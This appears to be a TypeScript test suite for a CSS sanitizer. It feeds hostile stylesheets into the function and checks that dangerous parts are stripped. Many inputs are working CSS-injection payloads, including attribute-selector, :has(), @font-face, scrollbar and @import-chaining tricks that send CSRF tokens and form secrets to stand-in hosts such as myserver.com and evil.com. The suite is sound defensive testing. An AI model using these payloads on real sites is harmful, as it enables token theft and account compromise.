import { expect, test, describe } from "vite-plus/test";
import { sanitizeCSS } from "../src/index.ts";

describe("at-rules", () => {
  test("strips @import with string URL", () => {
    expect(sanitizeCSS('@import "style.css";')).toBe("");
  });

  test("strips @import with url()", () => {
    expect(sanitizeCSS("@import url(style.css);")).toBe("");
  });

  test("strips @import with media query", () => {
    expect(sanitizeCSS('@import "style.css" screen;')).toBe("");
  });

  test("strips @import without semicolon at EOF", () => {
    expect(sanitizeCSS('@import "style.css"')).toBe("");
  });

  test("strips escaped @import", () => {
    expect(sanitizeCSS('@\\69 mport "style.css";')).toBe("");
  });

  test("strips uppercase @IMPORT", () => {
    expect(sanitizeCSS('@IMPORT "style.css";')).toBe("");
  });

  test("strips @charset", () => {
    expect(sanitizeCSS('@charset "UTF-8";')).toBe("");
  });

  test("strips @namespace", () => {
    expect(sanitizeCSS("@namespace svg url(http://www.w3.org/2000/svg);")).toBe("");
  });

  test("keeps @media, sanitizes contents", () => {
    const input =
      '@media (max-width: 100px) { .foo { background: url("javascript:alert(1)"); color: red; } }';
    const result = sanitizeCSS(input);
    expect(result).toContain("@media");
    expect(result).toContain("color: red");
    expect(result).not.toContain("url(");
  });

  test("keeps @keyframes, sanitizes contents", () => {
    const input = "@keyframes fade { from { opacity: 0; background: url(x); } to { opacity: 1; } }";
    const result = sanitizeCSS(input);
    expect(result).toContain("@keyframes");
    expect(result).toContain("opacity: 0");
    expect(result).toContain("opacity: 1");
    expect(result).not.toContain("url(");
  });

  test("keeps @font-face, sanitizes src url()", () => {
    const input = '@font-face { font-family: "MyFont"; src: url(font.woff); }';
    const result = sanitizeCSS(input);
    expect(result).toContain("@font-face");
    expect(result).toContain('font-family: "MyFont"');
    expect(result).not.toContain("url(");
  });

  test("keeps @supports", () => {
    const input = "@supports (display: grid) { .foo { display: grid; } }";
    const result = sanitizeCSS(input);
    expect(result).toContain("@supports");
    expect(result).toContain("display: grid");
  });

  test("strips @import but keeps surrounding rules", () => {
    const input = '.a { color: red; } @import "evil.css"; .b { color: blue; }';
    const result = sanitizeCSS(input);
    expect(result).toContain("color: red");
    expect(result).toContain("color: blue");
    expect(result).not.toContain("@import");
    expect(result).not.toContain("evil.css");
  });

  test("blocklistAtRules option extends defaults", () => {
    const input = '@font-face { font-family: "MyFont"; } .a { color: red; }';
    const result = sanitizeCSS(input, { blocklistAtRules: ["font-face"] });
    expect(result).not.toContain("@font-face");
    expect(result).toContain("color: red");
  });
});

describe("functions", () => {
  test("strips url() with javascript: protocol", () => {
    expect(sanitizeCSS('.a { background: url("javascript:alert(1)"); }')).toBe(".a {}");
  });

  test("allows url() with data: protocol", () => {
    const result = sanitizeCSS(".a { background: url('data:image/png;base64,iVBOR='); }");
    expect(result).toContain("url('data:image/png;base64,iVBOR=')");
  });

  test("strips url() with http: protocol", () => {
    expect(sanitizeCSS(".a { background: url(http://evil.com/x.png); }")).toBe(".a {}");
  });

  test("strips url() with fragment", () => {
    expect(sanitizeCSS(".a { background: url(#frag); }")).toBe(".a {}");
  });

  test("strips url() with whitespace inside", () => {
    expect(sanitizeCSS(".a { background: url(  x  ); }")).toBe(".a {}");
  });

  test("strips escaped url() function name", () => {
    expect(sanitizeCSS('.a { background: ur\\6c("javascript:alert(1)"); }')).toBe(".a {}");
  });

  test("strips uppercase URL()", () => {
    expect(sanitizeCSS('.a { background: URL("javascript:alert(1)"); }')).toBe(".a {}");
  });

  test("strips url() with single quotes", () => {
    expect(sanitizeCSS(".a { background: url('javascript:alert(1)'); }")).toBe(".a {}");
  });

  test("strips url() without quotes", () => {
    expect(sanitizeCSS(".a { background: url(javascript:alert(1)); }")).toBe(".a {}");
  });

  test("strips expression()", () => {
    expect(sanitizeCSS(".a { width: expression(alert(1)); }")).toBe(".a {}");
  });

  test("strips expression() with nested parens", () => {
    expect(sanitizeCSS(".a { width: expression(if(1>0){alert(1)}); }")).toBe(".a {}");
  });

  test("strips uppercase EXPRESSION()", () => {
    expect(sanitizeCSS(".a { width: EXPRESSION(alert(1)); }")).toBe(".a {}");
  });

  test("strips escaped expression()", () => {
    expect(sanitizeCSS(".a { width: expressio\\6e(alert(1)); }")).toBe(".a {}");
  });

  test("strips multiple url() in one value, keeps rest", () => {
    const result = sanitizeCSS(".a { background: url(a) url(b) red; }");
    expect(result).toBe(".a { background: red;}");
  });

  test("strips url() mixed with other values", () => {
    const result = sanitizeCSS(".a { background: red url(x) no-repeat; }");
    expect(result).toBe(".a { background: red no-repeat;}");
  });

  test("keeps calc() function", () => {
    const result = sanitizeCSS(".a { width: calc(100% - 10px); }");
    expect(result).toContain("calc(100% - 10px)");
  });

  test("keeps var() function", () => {
    const result = sanitizeCSS(".a { color: var(--my-color); }");
    expect(result).toContain("var(--my-color)");
  });

  test("keeps rgb() function", () => {
    const result = sanitizeCSS(".a { color: rgb(255, 0, 0); }");
    expect(result).toContain("rgb(255, 0, 0)");
  });

  test("strips url() inside calc-like nesting context", () => {
    const result = sanitizeCSS(".a { background: url(x) no-repeat; }");
    expect(result).not.toContain("url(");
    expect(result).toContain("no-repeat");
  });
});

describe("data: URLs in url()", () => {
  test("allows unquoted data: URL", () => {
    const result = sanitizeCSS(".a { background: url(data:image/png;base64,iVBOR=); }");
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
  });

  test("allows double-quoted data: URL", () => {
    const result = sanitizeCSS('.a { background: url("data:image/png;base64,iVBOR="); }');
    expect(result).toContain('url("data:image/png;base64,iVBOR=")');
  });

  test("allows single-quoted data: URL", () => {
    const result = sanitizeCSS(".a { background: url('data:image/png;base64,iVBOR='); }");
    expect(result).toContain("url('data:image/png;base64,iVBOR=')");
  });

  test("allows data: URL with leading whitespace inside parens", () => {
    const result = sanitizeCSS(".a { background: url(  data:image/png;base64,iVBOR=  ); }");
    expect(result).toContain("data:image/png");
  });

  test("allows uppercase DATA: scheme (case-insensitive)", () => {
    const result = sanitizeCSS(".a { background: url(DATA:image/png;base64,iVBOR=); }");
    expect(result).toContain("DATA:image/png");
  });

  test("allows data: URL in @font-face src", () => {
    const input = '@font-face { font-family: "f"; src: url(data:font/woff2;base64,d09GM=); }';
    const result = sanitizeCSS(input);
    expect(result).toContain("url(data:font/woff2;base64,d09GM=)");
  });

  test("allows data: URL mixed with non-data url() — strips only non-data", () => {
    const input = ".a { background: url(http://evil.com) url(data:image/png;base64,iVBOR=) red; }";
    const result = sanitizeCSS(input);
    expect(result).not.toContain("evil.com");
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
    expect(result).toContain("red");
  });

  test("allows data: URL nested inside image-set()", () => {
    const input = ".a { background: image-set(url(data:image/png;base64,iVBOR=) 1x); }";
    const result = sanitizeCSS(input);
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
  });

  test("strips non-data url() nested alongside data: url() in image-set()", () => {
    const input =
      ".a { background: image-set(url(http://evil.com) 1x, url(data:image/png;base64,iVBOR=) 2x); }";
    const result = sanitizeCSS(input);
    expect(result).not.toContain("evil.com");
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
  });

  test("allows data: URL in @keyframes", () => {
    const input = "@keyframes x { 0% { background: url(data:image/png;base64,iVBOR=); } }";
    const result = sanitizeCSS(input);
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
  });

  test("allows data: URL in custom property", () => {
    const input = ".a { --bg: url(data:image/png;base64,iVBOR=); }";
    const result = sanitizeCSS(input);
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
  });

  test("allows data: URL in scrollbar background", () => {
    const input =
      "div::-webkit-scrollbar:vertical { background: url(data:image/png;base64,iVBOR=); }";
    const result = sanitizeCSS(input);
    expect(result).toContain("url(data:image/png;base64,iVBOR=)");
  });

  test("still strips @import with data: URL (prevents importing unsanitized CSS)", () => {
    expect(sanitizeCSS("@import url(data:text/css,@import url(evil));")).toBe("");
  });

  test("still strips @import with quoted data: URL", () => {
    expect(sanitizeCSS('@import "data:text/css,.x{background:url(evil)}";')).toBe("");
  });

  test("does not match 'data' without colon as data URL", () => {
    expect(sanitizeCSS(".a { background: url(data-evil.com); }")).toBe(".a {}");
  });

  test("allows data: SVG URL (scripts don't execute in CSS resource context)", () => {
    const input = ".a { background: url(data:image/svg+xml,<svg></svg>); }";
    const result = sanitizeCSS(input);
    expect(result).toContain("url(data:image/svg+xml,<svg></svg>)");
  });
});

describe("properties", () => {
  test("strips behavior property entirely", () => {
    expect(sanitizeCSS(".a { behavior: url(evil.htc); }")).toBe(".a {}");
  });

  test("strips BEHAVIOR (uppercase)", () => {
    expect(sanitizeCSS(".a { BEHAVIOR: url(evil.htc); }")).toBe(".a {}");
  });

  test("strips escaped behavior property", () => {
    expect(sanitizeCSS(".a { beh\\61 vior: url(evil.htc); }")).toBe(".a {}");
  });

  test("strips -moz-binding property", () => {
    expect(sanitizeCSS(".a { -moz-binding: url(evil.xml); }")).toBe(".a {}");
  });

  test("strips blocklisted property but keeps other declarations", () => {
    const result = sanitizeCSS(".a { color: red; behavior: url(evil.htc); font-size: 14px; }");
    expect(result).toContain("color: red");
    expect(result).toContain("font-size: 14px");
    expect(result).not.toContain("behavior");
    expect(result).not.toContain("url(");
  });

  test("blocklistProperties option extends defaults", () => {
    const result = sanitizeCSS(".a { position: fixed; color: red; }", {
      blocklistProperties: ["position"],
    });
    expect(result).not.toContain("position");
    expect(result).toContain("color: red");
  });

  test("does not strip behavior used as selector", () => {
    const result = sanitizeCSS("behavior:hover { color: red; }");
    expect(result).toContain("behavior:hover");
    expect(result).toContain("color: red");
  });
});

describe("declaration handling", () => {
  test("declaration with only url() is fully removed", () => {
    expect(sanitizeCSS('.a { background: url("javascript:alert(1)"); }')).toBe(".a {}");
  });

  test("declaration with url() and other values keeps the rest", () => {
    const result = sanitizeCSS('.a { background: red url("javascript:alert(1)") no-repeat; }');
    expect(result).toBe(".a { background: red no-repeat;}");
  });

  test("custom property with url() stripped, declaration removed if empty", () => {
    expect(sanitizeCSS(".a { --x: url(evil); }")).toBe(".a {}");
  });

  test("custom property with url() and other values keeps the rest", () => {
    const result = sanitizeCSS(".a { --x: red url(evil); }");
    expect(result).toBe(".a { --x: red;}");
  });

  test("!important preserved on kept declarations", () => {
    const result = sanitizeCSS(".a { color: red !important; }");
    expect(result).toContain("color: red !important");
  });

  test("declaration with only url() and !important is removed", () => {
    expect(sanitizeCSS(".a { background: url(x) !important; }")).toBe(".a {}");
  });

  test("declaration without trailing semicolon", () => {
    const result = sanitizeCSS(".a { color: red }");
    expect(result).toContain("color: red");
  });

  test("multiple declarations with mixed stripping", () => {
    const result = sanitizeCSS(".a { color: red; background: url(x); font-size: 14px; }");
    expect(result).toContain("color: red");
    expect(result).toContain("font-size: 14px");
    expect(result).not.toContain("url(");
  });
});

describe("context safety", () => {
  test("url() inside a string is preserved (not a function call)", () => {
    const result = sanitizeCSS('.a { content: "url(javascript:alert(1))"; }');
    expect(result).toContain('"url(javascript:alert(1))"');
  });

  test("real url() function call is stripped", () => {
    const result = sanitizeCSS('.a { content: url("javascript:alert(1)"); }');
    expect(result).not.toContain("url(");
    expect(result).not.toContain("javascript");
  });

  test("comments are stripped from output", () => {
    const result = sanitizeCSS("/* comment */ .a { color: red; /* inline */ }");
    expect(result).not.toContain("comment");
    expect(result).not.toContain("inline");
    expect(result).toContain("color: red");
  });

  test("comment containing @import does not trigger stripping", () => {
    const result = sanitizeCSS("/* @import url(evil.css); */ .a { color: red; }");
    expect(result).toContain("color: red");
    expect(result).not.toContain("@import");
  });

  test("string containing semicolon does not break parsing", () => {
    const result = sanitizeCSS('.a { content: "a;b;c"; color: red; }');
    expect(result).toContain('"a;b;c"');
    expect(result).toContain("color: red");
  });

  test("string containing braces does not break parsing", () => {
    const result = sanitizeCSS('.a { content: "{}"; color: red; }');
    expect(result).toContain('"{}"');
    expect(result).toContain("color: red");
  });

  test("paren depth tracking — semicolons inside functions", () => {
    const result = sanitizeCSS(".a { width: calc(100% - 10px); color: red; }");
    expect(result).toContain("calc(100% - 10px)");
    expect(result).toContain("color: red");
  });

  test("paren depth tracking — braces inside functions", () => {
    const result = sanitizeCSS(".a { content: attr(data-{x}); color: red; }");
    expect(result).toContain("color: red");
  });
});

describe("edge cases", () => {
  test("empty input", () => {
    expect(sanitizeCSS("")).toBe("");
  });

  test("only whitespace", () => {
    expect(sanitizeCSS("   \n\t  ")).toBe("");
  });

  test("only comments", () => {
    expect(sanitizeCSS("/* hello */")).toBe("");
  });

  test("only dangerous code", () => {
    expect(sanitizeCSS('@import "evil.css";')).toBe("");
  });

  test("all dangerous patterns combined", () => {
    const input = `
      @import "evil.css";
      @charset "UTF-7";
      .a { behavior: url(evil.htc); }
      .b { background: url("javascript:alert(1)"); }
      .c { width: expression(alert(1)); }
      .d { -moz-binding: url(evil.xml); }
    `;
    const result = sanitizeCSS(input);
    expect(result).not.toContain("@import");
    expect(result).not.toContain("@charset");
    expect(result).not.toContain("behavior");
    expect(result).not.toContain("url(");
    expect(result).not.toContain("expression");
    expect(result).not.toContain("-moz-binding");
  });

  test("valid CSS with no dangerous code is preserved", () => {
    const input = ".a { color: red; font-size: 14px; } .b { margin: 0; }";
    const result = sanitizeCSS(input);
    expect(result).toContain("color: red");
    expect(result).toContain("font-size: 14px");
    expect(result).toContain("margin: 0");
  });

  test("unbalanced braces — no crash", () => {
    const result = sanitizeCSS(".a { color: red; .b { color: blue; }");
    expect(result).toContain("color: red");
    expect(result).toContain("color: blue");
  });

  test("extra closing brace — no crash", () => {
    const result = sanitizeCSS(".a { color: red; } } }");
    expect(result).toContain("color: red");
  });

  test("unbalanced parens — no crash", () => {
    expect(() => sanitizeCSS(".a { width: calc(100%; }")).not.toThrow();
  });

  test("nested at-rules with dangerous content", () => {
    const input = "@media screen { @keyframes x { from { background: url(evil); opacity: 0; } } }";
    const result = sanitizeCSS(input);
    expect(result).toContain("@media");
    expect(result).toContain("@keyframes");
    expect(result).toContain("opacity: 0");
    expect(result).not.toContain("url(");
  });

  test("complex real-world CSS", () => {
    const input = `
      @import url(reset.css);
      @media (max-width: 768px) {
        .container { width: 100%; }
      }
      .btn {
        display: inline-block;
        padding: 10px 20px;
        background: #007bff url("data:image/svg+xml,evil") no-repeat;
        color: white;
        cursor: pointer;
      }
      @keyframes pulse {
        0% { transform: scale(1); }
        50% { transform: scale(1.1); }
        100% { transform: scale(1); }
      }
    `;
    const result = sanitizeCSS(input);
    expect(result).not.toContain("@import");
    expect(result).toContain("@media");
    expect(result).toContain("width: 100%");
    expect(result).toContain("display: inline-block");
    expect(result).toContain('background: #007bff url("data:image/svg+xml,evil") no-repeat');
    expect(result).toContain("color: white");
    expect(result).toContain("@keyframes");
    expect(result).toContain("transform: scale(1)");
    expect(result).toContain("transform: scale(1.1)");
  });

  test("null bytes replaced", () => {
    const result = sanitizeCSS(".a { color: red\0; }");
    expect(result).toContain("color: red");
    expect(result).not.toContain("\0");
  });

  test("CRLF normalized", () => {
    const result = sanitizeCSS(".a {\r\n  color: red;\r\n}");
    expect(result).toContain("color: red");
    expect(result).not.toContain("\r");
  });

  test("multiple selectors", () => {
    const result = sanitizeCSS("a, b, c { color: red; }");
    expect(result).toContain("a, b, c");
    expect(result).toContain("color: red");
  });

  test("pseudo-class selectors", () => {
    const result = sanitizeCSS("a:hover { color: red; }");
    expect(result).toContain("a:hover");
    expect(result).toContain("color: red");
  });

  test("descendant selector with pseudo-class", () => {
    const result = sanitizeCSS("a :hover { color: red; }");
    expect(result).toContain("color: red");
  });

  test("attribute selector", () => {
    const result = sanitizeCSS('[data-x="1"] { color: red; }');
    expect(result).toContain("color: red");
  });

  test("deeply nested rules", () => {
    const input = "@media a { @supports b { .c { color: red; } } }";
    const result = sanitizeCSS(input);
    expect(result).toContain("@media");
    expect(result).toContain("@supports");
    expect(result).toContain("color: red");
  });
});

// Attack vectors from "Beyond XSS" Ch3: CSS Injection (Part 1 & 2)
// https://aszx87410.github.io/beyond-xss/en/ch3/css-injection/
// https://aszx87410.github.io/beyond-xss/en/ch3/css-injection-2/
describe("beyond-xss ch3 attack vectors", () => {
  describe("Part 1: attribute selector + url() exfiltration", () => {
    test("blocks attribute selector + background url() exfiltration", () => {
      const input = `
        input[name="secret"][value^="a"] { background: url(https://myserver.com?q=a) }
        input[name="secret"][value^="b"] { background: url(https://myserver.com?q=b) }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).toContain('input[name="secret"][value^="a"]');
    });

    test("blocks url() with javascript: protocol in background", () => {
      const input = '.x { background: url("javascript:alert(1)"); }';
      expect(sanitizeCSS(input)).toBe(".x {}");
    });

    test("blocks suffix selector + url() exfiltration", () => {
      const input = 'input[name="secret"][value$="a"] { background: url(https://evil.com?a) }';
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("evil.com");
    });

    test("blocks contains selector + url() exfiltration", () => {
      const input = 'input[name="secret"][value*="a"] { background: url(https://evil.com?a) }';
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
    });
  });

  describe("Part 1: :has() selector exfiltration", () => {
    test("blocks :has() + url() exfiltration from hidden inputs", () => {
      const input =
        'form:has(input[name="csrf-token"][value^="a"]){ background: url(https://example.com?q=a) }';
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("example.com");
      expect(result).toContain(":has(");
    });

    test("blocks :has() targeting meta tags", () => {
      const input =
        'html:has(meta[name="csrf-token"][content^="a"]) { background: url(https://example.com?q=a); }';
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("example.com");
    });
  });

  describe("Part 1: making hidden elements visible + url()", () => {
    test("blocks meta display:block + url() exfiltration", () => {
      const input = `
        head, meta { display: block; }
        meta[name="csrf-token"][content^="a"] { background: url(https://example.com?q=a); }
      `;
      const result = sanitizeCSS(input);
      expect(result).toContain("display: block");
      expect(result).not.toContain("url(");
      expect(result).not.toContain("example.com");
    });

    test("preserves attr() in content (no external request)", () => {
      const input = "meta:before { content: attr(content); }";
      const result = sanitizeCSS(input);
      expect(result).toContain("attr(content)");
    });

    test("blocks url() even when combined with attr()", () => {
      const input = ".x { content: attr(data-x) url(https://evil.com); }";
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).toContain("attr(data-x)");
    });
  });

  describe("Part 1: sibling selector + url() exfiltration", () => {
    test("blocks + sibling selector + url() exfiltration", () => {
      const input =
        'input[name="csrf-token"][value^="a"] + input { background: url(https://example.com?q=a) }';
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("example.com");
    });
  });

  describe("Part 2: @import chaining for dynamic style loading", () => {
    test("blocks @import url() chaining", () => {
      const input = "@import url(https://myserver.com/start?len=8)";
      expect(sanitizeCSS(input)).toBe("");
    });

    test("blocks multiple @import chain entries", () => {
      const input = `
        @import url(https://myserver.com/payload?len=1)
        @import url(https://myserver.com/payload?len=2)
        @import url(https://myserver.com/payload?len=3)
      `;
      const result = sanitizeCSS(input);
      expect(result).toBe("");
    });

    test("blocks @import with string URL (no url() function)", () => {
      expect(sanitizeCSS('@import "https://myserver.com/payload";')).toBe("");
    });

    test("blocks @import wrapped in style tags context", () => {
      const input = "@import url(https://myserver.com/payload?len=1)";
      expect(sanitizeCSS(input)).toBe("");
    });
  });

  describe("Part 2: @font-face unicode-range exfiltration", () => {
    test("strips url() from @font-face src, blocking font load", () => {
      const input = `
        @font-face {
          font-family: "f1";
          src: url(https://myserver.com?q=1);
          unicode-range: U+31;
        }
      `;
      const result = sanitizeCSS(input);
      expect(result).toContain("@font-face");
      expect(result).toContain('font-family: "f1"');
      expect(result).toContain("unicode-range: U+31");
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).not.toContain("src:");
    });

    test("strips url() from @font-face with multiple font definitions", () => {
      const input = `
        @font-face { font-family: "f1"; src: url(https://myserver.com?q=1); unicode-range: U+31; }
        @font-face { font-family: "fa"; src: url(https://myserver.com?q=a); unicode-range: U+61; }
        div { font-family: f1, fa; }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).toContain("font-family: f1, fa");
    });

    test("preserves local() in @font-face src (no external request)", () => {
      const input = `@font-face { font-family: "fa"; src: local('Comic Sans MS'); unicode-range: U+41; }`;
      const result = sanitizeCSS(input);
      expect(result).toContain("local('Comic Sans MS')");
      expect(result).not.toContain("url(");
    });
  });

  describe("Part 2: font height difference + scrollbar url()", () => {
    test("blocks scrollbar background url() exfiltration", () => {
      const input = `
        div::-webkit-scrollbar:vertical {
          background: url(https://myserver.com?q=a);
        }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).toContain("div::-webkit-scrollbar:vertical");
    });

    test("blocks scrollbar url() with var() wrapper", () => {
      const input = `
        div { --leak: url(http://myserver.com?C); }
        div::-webkit-scrollbar:vertical { background: var(--leak); }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).toContain("var(--leak)");
    });

    test("preserves local() font for height attack but blocks url() exfil", () => {
      const input = `
        @font-face {
          font-family: "fa";
          src: local('Comic Sans MS');
          unicode-range: U+41;
        }
        div {
          font-size: 30px;
          height: 40px;
          width: 100px;
          font-family: fa, "Courier New";
          overflow-y: auto;
        }
        div::-webkit-scrollbar:vertical {
          background: url(https://myserver.com?q=a);
        }
      `;
      const result = sanitizeCSS(input);
      expect(result).toContain("local('Comic Sans MS')");
      expect(result).toContain("overflow-y: auto");
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
    });
  });

  describe("Part 2: ligature + scrollbar exfiltration", () => {
    test("blocks @font-face url() for ligature font loading", () => {
      const input = `
        @font-face {
          font-family: "hack";
          src: url(https://myserver.com/font.woff);
        }
        script {
          display: block;
          font-family: "hack";
          overflow-x: auto;
          width: 500px;
        }
        script::-webkit-scrollbar {
          background: url(https://myserver.com?leak);
        }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).toContain("display: block");
      expect(result).toContain('font-family: "hack"');
    });

    test("blocks script content display + scrollbar url() exfiltration", () => {
      const input = `
        head, script { display: block; }
        script { font-family: "hack"; overflow-x: auto; width: 500px; }
        script::-webkit-scrollbar { background: url(https://evil.com?data); }
      `;
      const result = sanitizeCSS(input);
      expect(result).toContain("display: block");
      expect(result).not.toContain("url(");
      expect(result).not.toContain("evil.com");
    });
  });

  describe("Part 2: nested url() inside other functions", () => {
    test("strips url() nested inside image-set()", () => {
      const input = ".x { background: image-set(url(https://evil.com) 1x); }";
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("evil.com");
      expect(result).toContain("image-set(");
    });

    test("strips multiple url() nested inside image-set()", () => {
      const input = ".x { background: image-set(url(https://a.com) 1x, url(https://b.com) 2x); }";
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("a.com");
      expect(result).not.toContain("b.com");
    });

    test("strips expression() nested inside other functions", () => {
      const input = ".x { width: calc(expression(alert(1)) + 10px); }";
      const result = sanitizeCSS(input);
      expect(result).not.toContain("expression(");
      expect(result).not.toContain("alert");
    });

    test("strips url() nested deeply inside functions", () => {
      const input = ".x { background: foo(bar(url(https://evil.com))); }";
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("evil.com");
    });

    test("preserves non-dangerous nested functions like calc(var())", () => {
      const input = ".x { width: calc(var(--w) + 10px); }";
      const result = sanitizeCSS(input);
      expect(result).toContain("calc(var(--w) + 10px)");
    });
  });

  describe("Part 2: combined real-world attack scenarios", () => {
    test("blocks HackMD-style CSRF token exfiltration", () => {
      const input = `
        head, meta { display: block; }
        meta[name="csrf-token"][content^="a"] { background: url(https://b.myserver.com/leak?q=a) }
        meta[name="csrf-token"][content^="b"] { background: url(https://b.myserver.com/leak?q=b) }
        meta[name="csrf-token"][content^="c"] { background: url(https://b.myserver.com/leak?q=c) }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver.com");
      expect(result).toContain("display: block");
    });

    test("blocks prefix + suffix dual exfiltration", () => {
      const input = `
        input[name="secret"][value^="a"] { background: url(https://b.myserver.com/leak?q=a) }
        input[name="secret"][value$="a"] { border-background: url(https://b.myserver2.com/suffix?q=a) }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver");
    });

    test("blocks full @import chain + url() exfiltration combo", () => {
      const input = `
        @import url(https://myserver.com/start?len=8)
        input[name="secret"][value^="a"] { background: url(https://b.myserver.com/leak?q=a) }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("@import");
      expect(result).not.toContain("url(");
      expect(result).not.toContain("myserver");
    });

    test("blocks CSS animation-based exfiltration with url() keyframes", () => {
      const input = `
        @keyframes leak {
          0% { background: url(https://evil.com?c=0); }
          100% { background: url(https://evil.com?c=1); }
        }
        div { animation: leak 1s; }
      `;
      const result = sanitizeCSS(input);
      expect(result).not.toContain("url(");
      expect(result).not.toContain("evil.com");
      expect(result).toContain("@keyframes");
      expect(result).toContain("animation: leak 1s");
    });
  });
});
